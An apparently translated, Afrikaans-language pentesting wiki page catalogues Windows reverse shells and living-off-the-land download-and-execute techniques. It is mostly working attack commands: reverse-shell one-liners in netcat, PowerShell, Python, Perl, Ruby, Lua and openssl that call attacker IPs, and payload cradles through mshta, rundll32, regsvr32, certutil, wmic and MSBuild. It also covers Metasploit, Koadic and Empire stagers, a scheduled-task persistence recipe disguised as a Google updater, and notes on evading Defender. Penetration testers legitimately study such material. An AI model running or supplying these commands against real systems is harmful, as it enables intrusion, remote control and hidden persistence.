# <span class="translation-source-anchor" id="shells---windows"></span>Dopskulpte – Windows

{{#include ../../banners/hacktricks-training.md}}

## Lolbas

Die bladsy [lolbas-project.github.io](https://lolbas-project.github.io/) is vir Windows, net soos [https://gtfobins.github.io/](https://gtfobins.github.io/) vir Linux is.<sup>[[13]](#references)[[14]](#references)</sup>
Windows gebruik toegangstokens en voorregte vir prosesveiligheid, en Windows 11 bevat ook ’n opsionele `sudo`-opdrag.<sup>[[11]](#references)[[12]](#references)</sup> Dit is nuttig om te weet **hoe** sommige **binêre lêers** misbruik kan word om onverwagte aksies uit te voer, soos **die uitvoering van arbitrêre kode**.<sup>[[13]](#references)</sup>

Die basiese Windows-omgekeerde-dop-loerboodskappe wat hieronder versamel is, word ook in die kulleryblaaie van HighOn.Coffee en PayloadsAllTheThings gedokumenteer; pas paaie en geïnstalleerde tolke vir die teiken aan.<sup>[[1]](#references)[[4]](#references)</sup>

## NC

```bash
nc.exe -e cmd.exe <Attacker_IP> <PORT>
```

## NCAT

slagoffer

```
ncat.exe <Attacker_IP> <PORT>  -e "cmd.exe /c (cmd.exe  2>&1)"
#Encryption to bypass firewall
ncat.exe <Attacker_IP> <PORT eg.443> --ssl -e "cmd.exe /c (cmd.exe  2>&1)"
```

aanvaller

```
ncat -l <PORT>
#Encryption to bypass firewall
ncat -l <PORT eg.443> --ssl
```

## SBD

**[sbd](https://www.kali.org/tools/sbd/) is ’n draagbare en veilige alternatief vir Netcat**. Dit werk op Unix-agtige stelsels en Win32. Met kenmerke soos sterk enkripsie, programuitvoering, aanpasbare bronpoorte en deurlopende herkoppeling bied sbd ’n veelsydige oplossing vir TCP/IP-kommunikasie. Vir Windows-gebruikers kan die sbd.exe-weergawe van die Kali Linux-verspreiding as ’n betroubare plaasvervanger vir Netcat gebruik word.<sup>[[15]](#references)</sup>

```bash
# Victims machine
sbd -l -p 4444 -e bash -v -n
listening on port 4444


# Atackers
sbd 10.10.10.10 4444
id
uid=0(root) gid=0(root) groups=0(root)
```

## Python

```bash
#Windows
C:\Python27\python.exe -c "(lambda __y, __g, __contextlib: [[[[[[[(s.connect(('10.11.0.37', 4444)), [[[(s2p_thread.start(), [[(p2s_thread.start(), (lambda __out: (lambda __ctx: [__ctx.__enter__(), __ctx.__exit__(None, None, None), __out[0](lambda: None)][2])(__contextlib.nested(type('except', (), {'__enter__': lambda self: None, '__exit__': lambda __self, __exctype, __value, __traceback: __exctype is not None and (issubclass(__exctype, KeyboardInterrupt) and [True for __out[0] in [((s.close(), lambda after: after())[1])]][0])})(), type('try', (), {'__enter__': lambda self: None, '__exit__': lambda __self, __exctype, __value, __traceback: [False for __out[0] in [((p.wait(), (lambda __after: __after()))[1])]][0]})())))([None]))[1] for p2s_thread.daemon in [(True)]][0] for __g['p2s_thread'] in [(threading.Thread(target=p2s, args=[s, p]))]][0])[1] for s2p_thread.daemon in [(True)]][0] for __g['s2p_thread'] in [(threading.Thread(target=s2p, args=[s, p]))]][0] for __g['p'] in [(subprocess.Popen(['\\windows\\system32\\cmd.exe'], stdout=subprocess.PIPE, stderr=subprocess.STDOUT, stdin=subprocess.PIPE))]][0])[1] for __g['s'] in [(socket.socket(socket.AF_INET, socket.SOCK_STREAM))]][0] for __g['p2s'], p2s.__name__ in [(lambda s, p: (lambda __l: [(lambda __after: __y(lambda __this: lambda: (__l['s'].send(__l['p'].stdout.read(1)), __this())[1] if True else __after())())(lambda: None) for __l['s'], __l['p'] in [(s, p)]][0])({}), 'p2s')]][0] for __g['s2p'], s2p.__name__ in [(lambda s, p: (lambda __l: [(lambda __after: __y(lambda __this: lambda: [(lambda __after: (__l['p'].stdin.write(__l['data']), __after())[1] if (len(__l['data']) > 0) else __after())(lambda: __this()) for __l['data'] in [(__l['s'].recv(1024))]][0] if True else __after())())(lambda: None) for __l['s'], __l['p'] in [(s, p)]][0])({}), 's2p')]][0] for __g['os'] in [(__import__('os', __g, __g))]][0] for __g['socket'] in [(__import__('socket', __g, __g))]][0] for __g['subprocess'] in [(__import__('subprocess', __g, __g))]][0] for __g['threading'] in [(__import__('threading', __g, __g))]][0])((lambda f: (lambda x: x(x))(lambda y: f(lambda: y(y)()))), globals(), __import__('contextlib'))"
```

## Perl

```bash
perl -e 'use Socket;$i="ATTACKING-IP";$p=80;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
perl -MIO -e '$c=new IO::Socket::INET(PeerAddr,"ATTACKING-IP:80");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'
```

## Ruby

```bash
#Windows
ruby -rsocket -e 'c=TCPSocket.new("[IPADDR]","[PORT]");while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'
```

## Lua

```bash
lua5.1 -e 'local host, port = "127.0.0.1", 4444 local socket = require("socket") local tcp = socket.tcp() local io = require("io") tcp:connect(host, port); while true do local cmd, status, partial = tcp:receive() local f = io.popen(cmd, 'r') local s = f:read("*a") f:close() tcp:send(s) if status == "closed" then break end end tcp:close()'
```

## OpenSSH

Aanvaller (Kali)

```bash
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes #Generate certificate
openssl s_server -quiet -key key.pem -cert cert.pem -port <l_port> #Here you will be able to introduce the commands
openssl s_server -quiet -key key.pem -cert cert.pem -port <l_port2> #Here yo will be able to get the response
```

Slagoffer

```bash
#Linux
openssl s_client -quiet -connect <ATTACKER_IP>:<PORT1>|/bin/bash|openssl s_client -quiet -connect <ATTACKER_IP>:<PORT2>

#Windows
openssl.exe s_client -quiet -connect <ATTACKER_IP>:<PORT1>|cmd.exe|openssl s_client -quiet -connect <ATTACKER_IP>:<PORT2>
```

## PowerShell

```bash
powershell -exec bypass -c "(New-Object Net.WebClient).Proxy.Credentials=[Net.CredentialCache]::DefaultNetworkCredentials;iwr('http://10.2.0.5/shell.ps1')|iex"
powershell "IEX(New-Object Net.WebClient).downloadString('http://10.10.14.9:8000/ipw.ps1')"
Start-Process -NoNewWindow powershell "IEX(New-Object Net.WebClient).downloadString('http://10.222.0.26:8000/ipst.ps1')"
echo IEX(New-Object Net.WebClient).DownloadString('http://10.10.14.13:8000/PowerUp.ps1') | powershell -noprofile
```

Proses wat netwerkoproep uitvoer: **powershell.exe**\
Loonvrag na skyf geskryf: **NEE** (_ten minste nêrens waar ek dit met procmon kon vind nie !_).<sup>[[5]](#references)</sup>

```bash
powershell -exec bypass -f \\webdavserver\folder\payload.ps1
```

Proses wat netwerkoproep uitvoer: **svchost.exe**\
Loonvrag na skyf geskryf: **WebDAV-kliënt se plaaslike kas**.<sup>[[5]](#references)</sup>

**Eenreëlige opdrag:**

```bash
$client = New-Object System.Net.Sockets.TCPClient("10.10.10.10",80);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
```

**Kry meer inligting oor verskillende PowerShell-doppe aan die einde van hierdie dokument**

## Mshta

- [Van hier af](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
mshta vbscript:Close(Execute("GetObject(""script:http://webserver/payload.sct"")"))
```

```bash
mshta http://webserver/payload.hta
```

```bash
mshta \\webdavserver\folder\payload.hta
```

#### <span class="translation-source-anchor" id="example-of-hta-psh-reverse-shell-use-hta-to-download-and-execute-ps-backdoor"></span>**Voorbeeld van ’n hta-psh-omgekeerde dop (gebruik hta om ’n PS-agterdeur af te laai en uit te voer)**

```xml
 <scRipt language="VBscRipT">CreateObject("WscrIpt.SheLL").Run "powershell -ep bypass -w hidden IEX (New-ObjEct System.Net.Webclient).DownloadString('http://119.91.129.12:8080/1.ps1')"</scRipt>
```

**Jy kan ’n Koadic-zombie baie maklik aflaai en uitvoer met die hta-stager**.<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="hta-example"></span>hta-voorbeeld

[**Van hier af**](https://gist.github.com/Arno0x/91388c94313b70a9819088ddf760683f).<sup>[[7]](#references)</sup>

```xml
<html>
<head>
<HTA:APPLICATION ID="HelloExample">
<script language="jscript">
        var c = "cmd.exe /c calc.exe";
        new ActiveXObject('WScript.Shell').Run(c);
</script>
</head>
<body>
<script>self.close();</script>
</body>
</html>
```

#### **Mshta - sct**

[**Van hier af**](https://gist.github.com/Arno0x/e472f58f3f9c8c0c941c83c58f254e17).<sup>[[8]](#references)</sup>

```xml
<?XML version="1.0"?>
<!-- rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";o=GetObject("script:http://webserver/scriplet.sct");window.close();  -->
<!-- mshta vbscript:Close(Execute("GetObject(""script:http://webserver/scriplet.sct"")")) -->
<!-- mshta vbscript:Close(Execute("GetObject(""script:C:\local\path\scriptlet.sct"")")) -->
<scriptlet>
<public>
</public>
<script language="JScript">
<![CDATA[
    var r = new ActiveXObject("WScript.Shell").Run("calc.exe");
]]>
</script>
</scriptlet>
```

#### **Mshta - Metasploit**

```bash
use exploit/windows/misc/hta_server
msf exploit(windows/misc/hta_server) > set srvhost 192.168.1.109
msf exploit(windows/misc/hta_server) > set lhost 192.168.1.109
msf exploit(windows/misc/hta_server) > exploit
```

```bash
Victim> mshta.exe //192.168.1.109:8080/5EEiDSd70ET0k.hta #The file name is given in the output of metasploit
```

**Deur Defender opgespoor**

## **Rundll32**

[**DLL-voorbeeld van ’n hallo-wêreld**](https://github.com/carterjones/hello-world-dll)

- [Van hier af](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
rundll32 \\webdavserver\folder\payload.dll,entrypoint
```

```bash
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication";o=GetObject("script:http://webserver/payload.sct");window.close();
```

**Deur Defender opgespoor**

**Rundll32 - sct**

Hergebruik die scriptlet wat in die [mshta - sct](#mshta-sct)-afdeling gewys word; die voorste kommentaar daarvan bevat die ooreenstemmende `rundll32.exe`-lanseerder.<sup>[[8]](#references)</sup>

#### **Rundll32 - Metasploit**

```bash
use windows/smb/smb_delivery
run
#You will be given the command to run in the victim: rundll32.exe \\10.2.0.5\Iwvc\test.dll,0
```

**Rundll32 - Koadic**

```bash
use stager/js/rundll32_js
set SRVHOST 192.168.1.107
set ENDPOINT sales
run
#Koadic will tell you what you need to execute inside the victim, it will be something like:
rundll32.exe javascript:"\..\mshtml, RunHTMLApplication ";x=new%20ActiveXObject("Msxml2.ServerXMLHTTP.6.0");x.open("GET","http://10.2.0.5:9997/ownmG",false);x.send();eval(x.responseText);window.close();
```

## Regsvr32

- [Van hier af](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
regsvr32 /u /n /s /i:http://webserver/payload.sct scrobj.dll
```

```
regsvr32 /u /n /s /i:\\webdavserver\folder\payload.sct scrobj.dll
```

**Deur Defender opgespoor**

#### <span class="translation-source-anchor" id="regsvr32--arbitrary-dll-export-with-i-argument-gatekeeping--persistence"></span>Regsvr32 – arbitrêre DLL-uitvoer met /i-argument (toegangsbeheer en volharding)

Benewens die laai van afgeleë scriptlets (`scrobj.dll`), sal `regsvr32.exe` ’n plaaslike DLL laai en sy `DllRegisterServer`/`DllUnregisterServer`-uitvoere aanroep. Pasgemaakte laaiers misbruik dit dikwels om arbitrêre kode uit te voer terwyl hulle soos ’n ondertekende LOLBin lyk. Twee handwerknotas wat in die praktyk waargeneem is:<sup>[[6]](#references)</sup>

- Poortwagter-argument: die DLL sluit af tensy ’n spesifieke skakelaar via `/i:<arg>` deurgegee word, bv. `/i:--type=renderer` om Chromium se renderer-kinderprosesse na te boots. Dit verminder toevallige uitvoering en bemoeilik sandkaste.
- Volharding: skeduleer `regsvr32` om die DLL stilweg en met hoë voorregte uit te voer, saam met die vereiste `/i`-argument, terwyl dit as ’n opdateertaak voorgedoen word:
  ```powershell
  Register-ScheduledTask \
    -Action (New-ScheduledTaskAction -Execute "regsvr32" -Argument "/s /i:--type=renderer \"%APPDATA%\Microsoft\SystemCertificates\<name>.dll\"") \
    -Trigger (New-ScheduledTaskTrigger -Once -At (Get-Date).AddMinutes(1) -RepetitionInterval (New-TimeSpan -Minutes 1)) \
    -TaskName 'GoogleUpdaterTaskSystem196.6.2928.90.{FD10B0DF-...}' \
    -TaskPath '\\GoogleSystem\\GoogleUpdater' \
    -Settings (New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -ExecutionTimeLimit 0 -DontStopOnIdleEnd) \
    -RunLevel Highest
  ```

Sien ook: Die ClickFix-variasie wat die knipbord na PowerShell gebruik, wat ’n JS-laaier op die stelsel plaas en later met `regsvr32` volhard.<sup>[[6]](#references)</sup>
{{#ref}}
../../generic-methodologies-and-resources/phishing-methodology/clipboard-hijacking.md
{{#endref}}


[**Van hier af**](https://gist.github.com/Arno0x/81a8b43ac386edb7b437fe1408b15da1).<sup>[[9]](#references)</sup>

```html
<?XML version="1.0"?>
<!-- regsvr32 /u /n /s /i:http://webserver/regsvr32.sct scrobj.dll -->
<!-- regsvr32 /u /n /s /i:\\webdavserver\folder\regsvr32.sct scrobj.dll -->
<scriptlet>
<registration
    progid="PoC"
    classid="{10001111-0000-0000-0000-0000FEEDACDC}" >
    <script language="JScript">
        <![CDATA[
            var r = new ActiveXObject("WScript.Shell").Run("calc.exe");
        ]]>
</script>
</registration>
</scriptlet>
```

#### **Regsvr32 - Metasploit**

```bash
use multi/script/web_delivery
set target 3
set payload windows/meterpreter/reverse/tcp
set lhost 10.2.0.5
run
#You will be given the command to run in the victim: regsvr32 /s /n /u /i:http://10.2.0.5:8080/82j8mC8JBblt.sct scrobj.dll
```

**Jy kan ’n Koadic-zombie baie maklik aflaai en uitvoer met die stager regsvr**.<sup>[[3]](#references)</sup>

## Certutil

- [Van hier af](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

Laai ’n B64dll af, dekodeer dit en voer dit uit.<sup>[[5]](#references)</sup>

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64 & certutil -decode payload.b64 payload.dll & C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil /logfile= /LogToConsole=false /u payload.dll
```

Laai ’n B64exe af, dekodeer dit en voer dit uit.<sup>[[5]](#references)</sup>

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64 & certutil -decode payload.b64 payload.exe & payload.exe
```

**Deur Defender opgespoor**

## **Cscript/Wscript**

```bash
powershell.exe -c "(New-Object System.NET.WebClient).DownloadFile('http://10.2.0.5:8000/reverse_shell.vbs',\"$env:temp\test.vbs\");Start-Process %windir%\system32\cscript.exe \"$env:temp\test.vbs\""
```

**Cscript - Metasploit**

```bash
msfvenom -p cmd/windows/reverse_powershell lhost=10.2.0.5 lport=4444 -f vbs > shell.vbs
```

**Deur Defender opgespoor**

## PS-Bat

```bash
\\webdavserver\folder\batchfile.bat
```

Proses wat ’n netwerkoproep doen: **svchost.exe**\
 loonvrag na skyf geskryf: **WebDAV-kliënt se plaaslike kas**.<sup>[[5]](#references)</sup>

```bash
msfvenom -p cmd/windows/reverse_powershell lhost=10.2.0.5 lport=4444 > shell.bat
impacket-smbserver -smb2support kali `pwd`
```

```bash
\\10.8.0.3\kali\shell.bat
```

**Deur Defender opgespoor**

## **MSIExec**

Aanvaller

```
msfvenom -p windows/meterpreter/reverse_tcp lhost=10.2.0.5 lport=1234 -f msi > shell.msi
python -m SimpleHTTPServer 80
```

Victim:

```
victim> msiexec /quiet /i \\10.2.0.5\kali\shell.msi
```

**Bespeur**

## **Wmic**

- [Van hier af](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
wmic os get /format:"https://webserver/payload.xsl"
```

Voorbeeld-xsl-lêer [van hier af](https://gist.github.com/Arno0x/fa7eb036f6f45333be2d6d2fd075d6a7).<sup>[[10]](#references)</sup>

```xml
<?xml version='1.0'?>
<stylesheet xmlns="http://www.w3.org/1999/XSL/Transform" xmlns:ms="urn:schemas-microsoft-com:xslt" xmlns:user="placeholder" version="1.0">
<output method="text"/>
    <ms:script implements-prefix="user" language="JScript">
        <![CDATA[
            var r = new ActiveXObject("WScript.Shell").Run("cmd.exe /c echo IEX(New-Object Net.WebClient).DownloadString('http://10.2.0.5/shell.ps1') | powershell -noprofile -");
        ]]>
    </ms:script>
</stylesheet>
```

**Nie opgespoor nie**

**Jy kan baie maklik ’n Koadic-zombie aflaai en uitvoer met die wmic-stager**.<sup>[[3]](#references)</sup>

## Msbuild

- [Van hier af](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```
cmd /V /c "set MB="C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe" & !MB! /noautoresponse /preprocess \\webdavserver\folder\payload.xml > payload.xml & !MB! payload.xml"
```

Hierdie projek beskryf MSBuildShell as ’n PowerShell-gasheer wat toepassingwitlyste en `powershell.exe`-beperkings kan omseil en ’n PowerShell-agtige dop kan bied.<sup>[[16]](#references)</sup>\
Laai dit eenvoudig af en voer dit uit: [https://raw.githubusercontent.com/Cn33liz/MSBuildShell/master/MSBuildShell.csproj](https://raw.githubusercontent.com/Cn33liz/MSBuildShell/master/MSBuildShell.csproj).<sup>[[16]](#references)</sup>

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\msbuild.exe MSBuildShell.csproj
```

**Nie opgespoor nie**

’n Kwaadwillige C#-projek kan ook ’n [MSBuild-ontwerpteikentaak laat loop wanneer dit in Visual Studio oopgemaak word](../../desktop-application-security/visual-studio-project-msbuild-execution.md), voordat iemand uitdruklik `MSBuild.exe` aanroep of die projek bou.<sup>[[28]](#references)</sup>

### <span class="translation-source-anchor" id="precompiled-net-tasks"></span>Vooraf saamgestelde .NET-take

In plaas daarvan om inlyn-C# in die projek in te sluit, registreer ’n **vooraf saamgestelde taak-DLL** met `UsingTask`.<sup>[[29]](#references)</sup> Die verwysde klas moet `Microsoft.Build.Framework.ITask` implementeer, gewoonlik deur van `Microsoft.Build.Utilities.Task` af te lei en `Execute()` te oorlaai. ’n Willekeurige .NET-DLL is nie voldoende nie.<sup>[[30]](#references)</sup>

Netskope het die volgende projeklêer (`NovosUpdater.csproj`) gedokumenteer saam met ’n hernoemde, deur Microsoft ondertekende .NET Framework MSBuild-uitvoerbare lêer (`NovosUpdater.exe`) en sy taak-DLL in ’n gids waarop die gebruiker skryftoestemming het. Die teiken roep die DLL-gesteunde taak aan sonder ’n inlyn-`CodeTaskFactory`-liggaam.<sup>[[31]](#references)</sup>

```xml
<?xml version="1.0" encoding="utf-8"?>
<Project DefaultTargets="Default" ToolsVersion="4.0" xmlns="http://schemas.microsoft.com/developer/msbuild/2003">
  <UsingTask TaskName="PhoneNumbers.Internal.DelegatingHandler" AssemblyFile="PhoneNumbers.dll" Runtime="CLR4" Architecture="*" />
  <Target Name="Default">
    <DelegatingHandler />
  </Target>
</Project>
```

Die gedokumenteerde aanroep gebruik die hernoemde MSBuild-uitvoerbare lêer:<sup>[[31]](#references)</sup>

```cmd
NovosUpdater.exe /nologo NovosUpdater.csproj /nodereuse:false
```

**Samestellinglaai:** ’n relatiewe `AssemblyFile` word opgelos teen die gids van die projek- of teikenlêer wat `UsingTask` verklaar, **nie die dop se huidige gids nie**. Registrasie alleen laai nie die samestelling nie. MSBuild laai dit wanneer die taak die eerste keer gebruik word.<sup>[[29]](#references)</sup>

**Looptyd en argitektuur:** `Runtime="CLR4"` vereis .NET Framework MSBuild. Die .NET-weergawe van MSBuild wat deur `dotnet build` gebruik word, kan nie `CLR4`-take uitvoer nie. As die lopende enjin nie aan die vereiste looptyd of argitektuur voldoen nie, kan MSBuild ’n afsonderlike taakgasheerproses gebruik in plaas daarvan om die taak binne die proses uit te voer.<sup>[[29]](#references)</sup>

## **CSC**

Stel C#-kode op die slagoffermasjien saam.<sup>[[17]](#references)[[18]](#references)</sup>

```
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe /unsafe /out:shell.exe shell.cs
```

Jy kan ’n basiese C#-omgekeerde dop hier aflaai: [https://gist.github.com/BankSecurity/55faad0d0c4259c623147db79b2a83cc](https://gist.github.com/BankSecurity/55faad0d0c4259c623147db79b2a83cc)

**Nie opgespoor nie**

## **Regasm/Regsvc**

- [Van hier af](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\regasm.exe /u \\webdavserver\folder\payload.dll
```

**Ek het dit nie probeer nie**

[**https://gist.github.com/Arno0x/71ea3afb412ec1a5490c657e58449182**](https://gist.github.com/Arno0x/71ea3afb412ec1a5490c657e58449182).<sup>[[2]](#references)</sup>

## Odbcconf

- [Van hier af](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
odbcconf /s /a {regsvr \\webdavserver\folder\payload_dll.txt}
```

**Ek het dit nie probeer nie**

[**https://gist.github.com/Arno0x/45043f0676a55baf484cbcd080bbf7c2**](https://gist.github.com/Arno0x/45043f0676a55baf484cbcd080bbf7c2).<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="powershell-shells"></span>PowerShell-skulpe

### PS-Nishang

[https://github.com/samratashok/nishang](https://github.com/samratashok/nishang)

In die **Shells** -lêergids is daar baie verskillende skulpe. Om Invoke-_PowerShellTcp.ps1_ af te laai en uit te voer, maak ’n kopie van die skrip en voeg dit aan die einde van die lêer by:<sup>[[19]](#references)</sup>

```
Invoke-PowerShellTcp -Reverse -IPAddress 10.2.0.5 -Port 4444
```

Begin om die skrip op ’n webbediener te bedien en voer dit aan die slagoffer se kant uit:<sup>[[19]](#references)[[20]](#references)[[21]](#references)</sup>

```
powershell -exec bypass -c "iwr('http://10.11.0.134/shell2.ps1')|iex"
```

Defender bespeur dit nie as kwaadwillige kode nie (nog nie, 3/04/2019).

**TODO: Gaan ander Nishang-skulpe na**

### **PS-Powercat**

[**https://github.com/besimorhino/powercat**](https://github.com/besimorhino/powercat)

Laai dit af, begin ’n webbediener, begin die luisteraar en voer dit aan die slagoffer se kant uit:<sup>[[22]](#references)</sup>

```
 powershell -exec bypass -c "iwr('http://10.2.0.5/powercat.ps1')|iex;powercat -c 10.2.0.5 -p 4444 -e cmd"
```

Defender bespeur dit nie as kwaadwillige kode nie (nog nie, 3/04/2019).

**Ander opsies wat powercat bied:**

Bindskulpe, omgekeerde skulp (TCP, UDP, DNS), poortaanstuur, oplaai/aflaai, genereer loonvragte, bedien lêers...<sup>[[22]](#references)</sup>

```
Serve a cmd Shell:
    powercat -l -p 443 -e cmd
Send a cmd Shell:
    powercat -c 10.1.1.1 -p 443 -e cmd
Send a powershell:
    powercat -c 10.1.1.1 -p 443 -ep
Send a powershell UDP:
    powercat -c 10.1.1.1 -p 443 -ep -u
TCP Listener to TCP Client Relay:
    powercat -l -p 8000 -r tcp:10.1.1.16:443
Generate a reverse tcp payload which connects back to 10.1.1.15 port 443:
    powercat -c 10.1.1.15 -p 443 -e cmd -g
Start A Persistent Server That Serves a File:
    powercat -l -p 443 -i C:\inputfile -rep
```

### Empire

[https://github.com/EmpireProject/Empire](https://github.com/EmpireProject/Empire)

Skep ’n PowerShell-lanseerder, stoor dit in ’n lêer en laai dit af en voer dit uit.<sup>[[23]](#references)[[26]](#references)[[27]](#references)</sup>

```
powershell -exec bypass -c "iwr('http://10.2.0.5/launcher.ps1')|iex;powercat -c 10.2.0.5 -p 4444 -e cmd"
```

**As kwaadwillige kode opgespoor**

### MSF-Unicorn

[https://github.com/trustedsec/unicorn](https://github.com/trustedsec/unicorn)

Skep ’n PowerShell-weergawe van die Metasploit-agterdeur met behulp van Unicorn.<sup>[[24]](#references)</sup>

```
python unicorn.py windows/meterpreter/reverse_https 10.2.0.5 443
```

Begin msfconsole met die geskepte hulpbron:<sup>[[24]](#references)</sup>

```
msfconsole -r unicorn.rc
```

Begin ’n webbediener wat die _powershell_attack.txt_ -lêer bedien, en voer dit op die slagoffer uit:<sup>[[24]](#references)</sup>

```
powershell -exec bypass -c "iwr('http://10.2.0.5/powershell_attack.txt')|iex"
```

**As kwaadwillige kode opgespoor**

## <span class="translation-source-anchor" id="more"></span>Meer

[PS>Attack](https://github.com/jaredhaight/PSAttack) PS-konsole met ’n paar voorafgelaaide aanvallende PS-modules (versleuteld)\
[https://gist.github.com/NickTyrer/92344766f1d4d48b15687e5e4bf6f9](https://gist.github.com/NickTyrer/92344766f1d4d48b15687e5e4bf6f93c)[\
WinPWN](https://github.com/SecureThisShit/WinPwn) PS-konsole met ’n paar aanvallende PS- modules en instaanbedieneropsporing (IEX).<sup>[[25]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Terugverbinding-dop-cheat sheet: PHP, ASP, Netcat, Bash en Python](https://highon.coffee/blog/reverse-shell-cheat-sheet/)
- [2] [Arno0x se GitHub Gists](https://gist.github.com/Arno0x)
- [3] [Koadic – COM-beheer- en -bevelraamwerk](https://www.hackingarticles.in/koadic-com-command-control-framework/)
- [4] [Omgekeerde dop-cheat sheet - PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)
- [5] [Windows-eenreëlkode om ’n afgeleë loonvrag af te laai en arbitrêre kode uit te voer](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/)
- [6] [Check Point Research – Onder die suiwer gordyn: Van RAT tot bouer tot kodeerder](https://research.checkpoint.com/2025/under-the-pure-curtain-from-rat-to-builder-to-coder/)
- [7] [calc.hta – HTA-voorbeeld van omgekeerde uitvoering (Arno0x-gist)](https://gist.github.com/Arno0x/91388c94313b70a9819088ddf760683f)
- [8] [scriptlet.sct – mshta/rundll32-scriptletvoorbeeld (Arno0x-gist)](https://gist.github.com/Arno0x/e472f58f3f9c8c0c941c83c58f254e17)
- [9] [regsvr32.sct – Regsvr32-scriptletvoorbeeld (Arno0x-gist)](https://gist.github.com/Arno0x/81a8b43ac386edb7b437fe1408b15da1)
- [10] [wmic.xsl – WMIC XSL-stylbladvoorbeeld (Arno0x-gist)](https://gist.github.com/Arno0x/fa7eb036f6f45333be2d6d2fd075d6a7)
- [11] [Toegangstekens – Win32-toepassings (Microsoft Learn)](https://learn.microsoft.com/en-us/windows/win32/secauthz/access-tokens)
- [12] [Sudo vir Windows (Microsoft Learn)](https://learn.microsoft.com/en-us/windows/advanced-settings/sudo/)
- [13] [LOLBAS](https://lolbas-project.github.io/)
- [14] [GTFOBins](https://gtfobins.github.io/)
- [15] [sbd | Kali Linux-nutsgoed](https://www.kali.org/tools/sbd/)
- [16] [MSBuildShell](https://github.com/Cn33liz/MSBuildShell)
- [17] [Samestelleropsies – taalkenmerkreëls (Microsoft Learn)](https://learn.microsoft.com/en-us/dotnet/csharp/language-reference/compiler-options/language)
- [18] [Samestelleropsies – uitvoeropsies (Microsoft Learn)](https://learn.microsoft.com/en-us/dotnet/csharp/language-reference/compiler-options/output)
- [19] [Nishang](https://github.com/samratashok/nishang)
- [20] [Invoke-WebRequest (Microsoft Learn)](https://learn.microsoft.com/en-us/powershell/module/Microsoft.PowerShell.Utility/Invoke-WebRequest?view=powershell-5.1)
- [21] [Invoke-Expression (Microsoft Learn)](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/invoke-expression?view=powershell-7.5)
- [22] [powercat](https://github.com/besimorhino/powercat)
- [23] [Empire (geargiveerde bewaarplek)](https://github.com/EmpireProject/Empire)
- [24] [Unicorn](https://github.com/trustedsec/unicorn)
- [25] [WinPwn](https://github.com/SecureThisShit/WinPwn)
- [26] [Empire-wiki](https://bc-security.gitbook.io/empire-wiki/)
- [27] [multi_generate_agent | Empire-wiki](https://bc-security.gitbook.io/empire-wiki/stagers/multi_generate_agent)
- [28] [Unit 42 - Blinder-tonnelveldtog teiken Irakse infrastruktuur](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)
- [29] [Microsoft Learn - UsingTask-element (MSBuild)](https://learn.microsoft.com/en-us/visualstudio/msbuild/usingtask-element-msbuild?view=visualstudio)
- [30] [Microsoft Learn - Skryf take vir MSBuild](https://learn.microsoft.com/en-us/visualstudio/msbuild/task-writing?view=visualstudio)
- [31] [Netskope Threat Labs - Binne PavinLoader se nuwe ketting](https://threatlabs.netskope.com/blog/2026/11/inside-pavinloader)

{{#include ../../banners/hacktricks-training.md}}
